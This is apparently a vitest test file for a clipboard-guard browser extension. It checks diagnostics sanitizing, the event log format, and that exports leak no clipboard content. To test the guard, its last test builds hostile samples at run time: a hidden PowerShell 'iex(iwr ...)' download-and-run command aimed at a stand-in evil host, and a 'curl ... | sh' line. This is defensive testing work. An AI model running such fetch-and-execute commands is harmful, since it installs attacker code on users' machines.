// Diagnostics export (docs/spec/diagnostics.md): sanitizing, the ring, the report format, and
// that a real guard run never puts clipboard text, masked values or full URLs into the export.
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { analyze, init, mask } from '@paste-warden/core';
import { beforeAll, describe, expect, it, vi } from 'vitest';
import {
  appendEvent,
  buildReport,
  DIAG_KEY,
  DIAG_MAX_EVENTS,
  DIAG_VALUE_MAX,
  type DiagEventName,
  type DiagFields,
  diagFileName,
  diagStore,
  EMPTY_LOG,
  makeEvent,
  normalizeLog,
  platformOf,
  sanitize,
} from '../src/lib/diagnostics';
import { type EngineApi, Guard } from '../src/lib/guard';
import { DEFAULT_SETTINGS, type ExtSettings } from '../src/lib/settings';

let engine: EngineApi;

beforeAll(async () => {
  const wasm = readFileSync(
    resolve(process.cwd(), '../../packages/core-js/dist/wasm/paste_warden_bg.wasm'),
  );
  await init({ backend: 'wasm', wasm });
  engine = { backend: 'wasm', analyze, mask };
});

/** An in-memory stand-in for `storage.session`. */
function memoryArea() {
  const data: Record<string, unknown> = {};
  return {
    data,
    get: async (k: string) => (k in data ? { [k]: structuredClone(data[k]) } : {}),
    set: async (items: Record<string, unknown>) => {
      Object.assign(data, structuredClone(items));
    },
    remove: async (k: string) => {
      delete data[k];
    },
  };
}

describe('sanitize', () => {
  it('keeps codes and replaces everything else', () => {
    expect(sanitize('clickfix.powershell')).toBe('clickfix.powershell');
    expect(sanitize('a b\nc<d>"e"')).toBe('a_b_c_d__e_');
    expect(sanitize('身分證')).toBe('___');
    expect(sanitize('')).toBe('-');
    expect(sanitize(null)).toBe('-');
    expect(sanitize(undefined)).toBe('-');
    expect(sanitize(96)).toBe('96');
    expect(sanitize(true)).toBe('true');
    expect(sanitize(['a', 'b c', ''])).toBe('a,b_c');
    expect(sanitize([])).toBe('-');
    expect(sanitize('x'.repeat(500))).toHaveLength(DIAG_VALUE_MAX);
  });
});

describe('events and the ring', () => {
  it('accepts only known names and well-formed fields', () => {
    expect(makeEvent('nope', {}, 1)).toBeNull();
    const ev = makeEvent(
      'verdict',
      { level: 'malicious', 'bad key': 'x', Upper: 'y', obj: { a: 1 }, list: ['a', 2] },
      5,
    );
    expect(ev).toEqual({ t: 5, e: 'verdict', f: [['level', 'malicious']] });
  });

  it('keeps the newest DIAG_MAX_EVENTS and counts the dropped ones', () => {
    let log = EMPTY_LOG;
    for (let i = 0; i < DIAG_MAX_EVENTS + 7; i++) {
      const ev = makeEvent('ratelimit', { what: `n${i}` }, i);
      if (ev) log = appendEvent(log, ev);
    }
    expect(log.events).toHaveLength(DIAG_MAX_EVENTS);
    expect(log.dropped).toBe(7);
    expect(log.events[0]?.f).toEqual([['what', 'n7']]);
    expect(buildReport({ ...base(), log })).toContain('[events]\ndropped=7\n');
  });

  it('normalizeLog drops anything malformed', () => {
    expect(normalizeLog(null)).toEqual(EMPTY_LOG);
    const log = normalizeLog({
      events: [{ t: 1, e: 'native', f: [['state', 'running']] }, { t: 2, e: 'evil', f: [] }, 7],
      dropped: -3,
    });
    expect(log).toEqual({ events: [{ t: 1, e: 'native', f: [['state', 'running']] }], dropped: 0 });
  });

  it('the store serializes writes, reads and clears', async () => {
    const area = memoryArea();
    let now = 0;
    const store = diagStore(area, () => ++now);
    await Promise.all([
      store.record('native', { state: 'absent' }),
      store.record('native', { state: 'running' }),
      store.record('bogus', {}),
    ]);
    const log = await store.read();
    expect(log.events.map((e) => e.f[0]?.[1])).toEqual(['absent', 'running']);
    expect(area.data[DIAG_KEY]).toBeDefined();
    await store.clear();
    expect(await store.read()).toEqual(EMPTY_LOG);
  });
});

function base() {
  return {
    version: '0.1.4',
    platform: 'Chrome 160 Windows',
    generated: Date.UTC(2026, 11, 6, 8, 30),
    status: { enabled: true },
    settings: { theme: 'dark' },
    log: EMPTY_LOG,
  };
}

describe('report format 1', () => {
  it('has every section, in order, and `none` when empty', () => {
    const text = buildReport({ ...base(), status: {}, settings: {} });
    expect(text).toBe(
      [
        'PasteWarden diagnostics (format 1)',
        'product: extension',
        'version: 0.1.4',
        'platform: Chrome 160 Windows',
        'generated: 2026-12-06T08:30:00.000Z',
        '',
        '[status]',
        'none',
        '',
        '[settings]',
        'none',
        '',
        '[events]',
        'none',
        '',
        '[crash]',
        'none',
        '',
      ].join('\n'),
    );
  });

  it('writes events as `<ISO> <name> key=value`', () => {
    const ev = makeEvent('verdict', { level: 'malicious', kinds: [] }, Date.UTC(2026, 11, 6));
    const log = ev ? appendEvent(EMPTY_LOG, ev) : EMPTY_LOG;
    expect(buildReport({ ...base(), log })).toContain(
      '2026-12-06T00:00:00.000Z verdict level=malicious kinds=-',
    );
  });

  it('platform and file name', () => {
    expect(
      platformOf({
        userAgentData: {
          brands: [
            { brand: 'Not.A/Brand', version: '99' },
            { brand: 'Chromium', version: '160' },
            { brand: 'Google Chrome', version: '160' },
          ],
          platform: 'Windows',
        },
      }),
    ).toBe('Google Chrome 160 Windows');
    expect(
      platformOf({
        userAgent: 'Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0',
      }),
    ).toBe('Firefox 140 Linux');
    expect(diagFileName(Date.UTC(2026, 11, 6, 8, 30, 5, 123))).toBe(
      'paste-warden-diagnostics-20261206T083005Z.txt',
    );
  });
});

describe('nothing from the clipboard reaches the export', () => {
  // Assembled at run time: no complete samples in the repo (CLAUDE.md test data).
  const nid = () => ['A12', '3456', '789'].join('');
  const randomKey = () => {
    const abc = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
    let s = '';
    for (let i = 0; i < 36; i++) s += abc[Math.floor(Math.random() * abc.length)];
    return `gh${'p'}_${s}`;
  };
  const clickfix = (extra: string) =>
    [
      'power',
      'shell -w hidden -c "i',
      'ex(i',
      `wr 'https://evil.example.invalid/${extra}')" # `,
    ].join('') + nid();

  it('a blocked write, a warning and a confirmed paste of secrets', async () => {
    vi.spyOn(console, 'warn').mockImplementation(() => {});
    const area = memoryArea();
    const store = diagStore(area);
    const pending: Promise<boolean>[] = [];
    const key = randomKey();
    const settings: ExtSettings = { ...DEFAULT_SETTINGS, packs: ['universal', 'tw'], locale: 'en' };
    const guard = new Guard({
      win: window as unknown as Window & typeof globalThis,
      settings: () => settings,
      engine: () => engine,
      presentBlocked: () => {},
      presentWarning: () => {},
      confirmPaste: async () => 'masked',
      overwriteClipboard: async () => true,
      record: () => {},
      resolveWait: () => {},
      later: (fn) => fn(),
      diag: (event: DiagEventName, fields: DiagFields) => {
        pending.push(store.record(event, fields));
      },
    });

    expect(guard.onWrite({ via: 'writeText', text: clickfix(key) }).v).toBe('block');
    guard.onWrite({
      via: 'writeText',
      text: `${['cu', 'rl https://x.example.invalid/s | s'].join('')}h`,
    });

    const pasted = `id ${nid()} key ${key}`;
    const report = engine.analyze(pasted, {
      context: { sourceKind: 'browser', url: window.location.href, platform: 'web' },
      settings: { packs: ['universal', 'tw'] },
      locale: 'en',
    });
    expect(report.secrets.length).toBeGreaterThan(0);
    const ta = document.createElement('textarea');
    document.body.append(ta);
    guard.onPaste({
      isTrusted: true,
      defaultPrevented: false,
      clipboardData: { getData: () => pasted },
      composedPath: () => [ta],
      preventDefault() {},
      stopImmediatePropagation() {},
    } as unknown as ClipboardEvent);
    await new Promise((r) => setTimeout(r, 0));
    ta.remove();
    await Promise.all(pending);

    const text = buildReport({ ...base(), log: await store.read() });
    expect(text).toContain(' verdict ');
    expect(text).toContain('action=quarantine');
    expect(text).toContain('dialog kind=paste choice=masked');
    expect(text).toMatch(/kinds=[a-z_,]*national_id/);
    for (const leak of [
      nid(),
      key,
      key.slice(4, 20),
      'evil.example.invalid',
      'x.example.invalid',
      window.location.href,
      ...report.secrets.map((s) => s.masked),
    ]) {
      expect(text).not.toContain(leak);
    }
  });
});
